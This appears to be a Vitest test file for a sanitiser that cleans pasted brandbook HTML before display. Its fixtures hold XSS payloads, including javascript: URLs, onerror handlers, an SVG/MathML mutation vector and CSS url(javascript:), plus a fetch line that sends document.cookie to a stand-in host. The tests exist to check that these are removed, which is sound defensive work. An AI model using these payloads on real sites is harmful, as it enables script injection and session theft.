// @vitest-environment jsdom
// Conversão e limpeza do HTML colado (Brandbook/Diagnóstico) antes de exibir no visualizador.
import { readFileSync, existsSync } from 'node:fs';
import DOMPurify from 'dompurify';
import { describe, expect, it } from 'vitest';
import { criarSanitizador, limparCss, mensagemValida, prepararDocumento } from '../../src/visualizador/preparar.js';

const sanitizar = criarSanitizador(DOMPurify(window));
const preparar = (html) => prepararDocumento(html, { DOMParser: window.DOMParser, sanitizar });

describe('prepararDocumento', () => {
  it('remove scripts, handlers e URLs perigosas', () => {
    const { corpo } = preparar(`<body>
      <script>alert(1)</script>
      <img src="x" onerror="alert(2)">
      <img src="https://exemplo.com/a.png">
      <a href="javascript:alert(3)">x</a>
      <a href="https://site.com" onmouseover="alert(4)">site</a>
      <iframe src="https://evil.test"></iframe>
      <form action="https://evil.test"><input name="senha"></form>
      <object data="x.swf"></object>
      <svg><a xlink:href="javascript:alert(5)"><text>t</text></a><use href="https://evil.test/sprite.svg#x"/><use href="#m-i"/></svg>
      <math><mtext><table><mglyph><style><img src=x onerror=alert(6)></style></mglyph></table></mtext></math>
      <div style="background:url(javascript:alert(7))">bg</div>
    </body>`);
    expect(corpo).not.toMatch(/<script|onerror|onmouseover|javascript:|<iframe|<form|<object|evil\.test/i);
    expect(corpo).toContain('https://exemplo.com/a.png');
    expect(corpo).toContain('href="https://site.com"');
    expect(corpo).toContain('href="#m-i"');
  });
  it('converte os botões de copiar do Brandbook ID', () => {
    const { corpo } = preparar(`<body>
      <div class="swatch" data-hex="#18334B" onclick="copyHex(this)">Azul</div>
      <pre id="css-tokens">--azul: #18334B;</pre>
      <button onclick="copyCode('css-tokens', this)">Copiar</button>
      <button onclick="fetch('https://evil.test?c='+document.cookie)">Outro</button>
      <span data-copiar="Montserrat">Fonte</span>
    </body>`);
    expect(corpo).toContain('data-id-copiar="#18334B"');
    expect(corpo).toContain('data-id-copiar-de="css-tokens"');
    expect(corpo).toContain('data-id-copiar="Montserrat"');
    expect(corpo).not.toMatch(/onclick|fetch|cookie/);
  });
  it('mantém estilos e só fontes do Google; limpa CSS perigoso', () => {
    const r = preparar(`<html class="tema" style="--a:1" onload="x()"><head>
      <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Montserrat:wght@400&display=swap">
      <link rel="stylesheet" href="https://evil.test/x.css">
      <style>@import url(https://evil.test/a.css); body{color:#123;background:url(javascript:alert(1))}</style>
      <title>Brandbook A</title></head><body class="b"><h1>Oi</h1><style>.x{color:red}</style></body></html>`);
    expect(r.fontes).toEqual(['https://fonts.googleapis.com/css2?family=Montserrat:wght@400&display=swap']);
    expect(r.estilos.join('\n')).toContain('body{color:#123');
    expect(r.estilos.join('\n')).not.toMatch(/evil\.test|javascript:/);
    expect(r.estilos.join('\n')).toContain('.x{color:red}');
    expect(r.corpo).not.toContain('<style');
    expect(r.raiz).toEqual({ html: { class: 'tema', style: '--a:1' }, body: { class: 'b' } });
    expect(r.titulo).toBe('Brandbook A');
  });
  it('limparCss tira @import externo e expression()', () => {
    expect(limparCss('@import "https://x.test/a.css"; a{b:expression(alert(1))}')).not.toMatch(/x\.test|expression/);
    expect(limparCss('@import url(https://fonts.googleapis.com/css2?family=X);')).toContain('fonts.googleapis.com');
  });
  const referencia = '/mnt/user-data/uploads/5f56cf3a-attachment.txt';
  it.skipIf(!existsSync('src/painel/modelos/brandbook-referencia.html'))('o Brandbook ID de referência mantém os botões e as seções', () => {
    const html = readFileSync('src/painel/modelos/brandbook-referencia.html', 'utf8');
    const r = preparar(html);
    expect((r.corpo.match(/data-id-copiar=/g) || []).length).toBe(5);
    expect((r.corpo.match(/data-id-copiar-de=/g) || []).length).toBe(2);
    expect(r.corpo).toContain('data-id-copiar-de="css-tokens"');
    expect(r.corpo).not.toMatch(/<script|onclick/);
    expect(r.fontes.length).toBe(1);
    expect(referencia).toBeTruthy();
  });
});

describe('mensagens do visualizador', () => {
  it('exige canal, tipo conhecido e limites', () => {
    expect(mensagemValida({ canal: 'c', tipo: 'pronto' }, 'c')).toBe(true);
    expect(mensagemValida({ canal: 'outro', tipo: 'pronto' }, 'c')).toBe(false);
    expect(mensagemValida({ canal: 'c', tipo: 'executar' }, 'c')).toBe(false);
    expect(mensagemValida({ canal: 'c', tipo: 'copiar', texto: 'x'.repeat(20001), pedido: 1 }, 'c')).toBe(false);
    expect(mensagemValida({ canal: 'c', tipo: 'copiar', texto: '#fff', pedido: 1 }, 'c')).toBe(true);
    expect(mensagemValida({ canal: 'c', tipo: 'abrir-link', url: 'javascript:alert(1)' }, 'c')).toBe(false);
    expect(mensagemValida({ canal: 'c', tipo: 'abrir-link', url: 'https://ok.test' }, 'c')).toBe(true);
    expect(mensagemValida(null, 'c')).toBe(false);
  });
});
